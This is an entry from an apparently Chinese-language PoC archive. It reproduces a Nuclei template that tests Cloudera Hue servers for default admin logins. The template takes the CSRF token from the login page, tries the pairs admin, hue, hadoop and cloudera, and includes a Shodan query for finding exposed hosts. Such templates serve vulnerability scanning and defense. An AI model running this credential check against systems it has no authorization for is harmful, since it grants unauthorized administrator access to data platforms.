---
title: 'hue-default-credential: Cloudera Hue Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: cloudera
product: Cloudera Hue
published: '2025-09-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cobbler/hue-default-credential.yaml
biupoc_url: https://poc.biu.life/ti/1C1q11SoVBpykzhZEK8qFlM4tp9zcYCTdaUuSgaakfaoz0-g8RzfTYoh-1B1wx1YopShe3X33FGkGHqcV0OHpbZxQlpY-P5y1jhHbA
references:
- https://community.cloudera.com/t5/Support-Questions/Hue-web-default-username/m-p/278566/highlight/true
- https://docs.oracle.com/en/cloud/paas/big-data-cloud/csbdi/access-cloudera-hue-manage-hadoop-data-and-services.html
- https://stackoverflow.com/questions/32422815/cloudera-hue-web-ui-default-password
- https://docs.cloudera.com/runtime/7.3.1/securing-hue/topics/hue-resetting-default-superuser.html
- https://hdfstutorial.com/blog/default-cloudera-hue-browser-username-password/
- https://docs.cloudera.com/runtime/7.3.1/securing-hue/topics/hue-users-groups.html
- https://github.com/cloudera/hue/blob/master/docs/docs-site/content/administrator/administration/user-management.md
- https://gethue.com/password-management-in-hue/
- https://blog.redbranch.net/2018/05/15/cloudera-hue-user-password-reset/
---

# hue-default-credential: Cloudera Hue Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1C1q11SoVBpykzhZEK8qFlM4tp9zcYCTdaUuSgaakfaoz0-g8RzfTYoh-1B1wx1YopShe3X33FGkGHqcV0OHpbZxQlpY-P5y1jhHbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cloudera Hue
- **收录日期**：2025-09-01
- **PoC 状态**：Public

## 描述

Cloudera Hue default admin credentials were discovered.SHODAN: title:"Hue - Welcome to Hue"

## PoC

```yaml
id: hue-default-credential

info:
  name: Cloudera Hue Default Admin Login
  author: For3stCo1d
  severity: high
  description: Cloudera Hue default admin credentials were discovered.
  reference:
    - https://github.com/cloudera/hue
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:cloudera:hue:*:*:*:*:*:*:*:*
  metadata:
    max-request: 8
    shodan-query: title:"Hue - Welcome to Hue"
    product: hue
    vendor: cloudera
  tags: hue,default-login,oss,cloudera,vuln

http:
  - raw:
      - |
        GET /hue/accounts/login?next=/ HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /hue/accounts/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        csrfmiddlewaretoken={{csrfmiddlewaretoken}}&username={{user}}&password={{pass}}&next=%2F

    attack: pitchfork
    payloads:
      user:
        - admin
        - hue
        - hadoop
        - cloudera
      pass:
        - admin
        - hue
        - hadoop
        - cloudera

    extractors:
      - type: regex
        name: csrfmiddlewaretoken
        part: body
        internal: true
        group: 1
        regex:
          - name='csrfmiddlewaretoken' value='(.+?)'
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - contains(tolower(body_1), 'welcome to hue')
          - contains(tolower(header_2), 'csrftoken=')
          - contains(tolower(header_2), 'sessionid=')
        condition: and

      - type: status
        status:
          - 302
# digest: 490a004630440220259450e8943d7245697fb59b7a800e9e42451a5da9f6e0609bb1d84200733f9b02202e87b43d12cc3fdcdb6b082124bf9f71f84a9263b8cfb1f8b949fb0738678004:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hue-default-credential-cloudera-hue-default-admin-login.yaml`](../../pocs/2025/2025_hue-default-credential-cloudera-hue-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cobbler/hue-default-credential.yaml
- https://community.cloudera.com/t5/Support-Questions/Hue-web-default-username/m-p/278566/highlight/true
- https://docs.oracle.com/en/cloud/paas/big-data-cloud/csbdi/access-cloudera-hue-manage-hadoop-data-and-services.html
- https://stackoverflow.com/questions/32422815/cloudera-hue-web-ui-default-password
- https://docs.cloudera.com/runtime/7.3.1/securing-hue/topics/hue-resetting-default-superuser.html
- https://hdfstutorial.com/blog/default-cloudera-hue-browser-username-password/
- https://docs.cloudera.com/runtime/7.3.1/securing-hue/topics/hue-users-groups.html
- https://github.com/cloudera/hue/blob/master/docs/docs-site/content/administrator/administration/user-management.md
- https://gethue.com/password-management-in-hue/
- https://blog.redbranch.net/2018/05/15/cloudera-hue-user-password-reset/
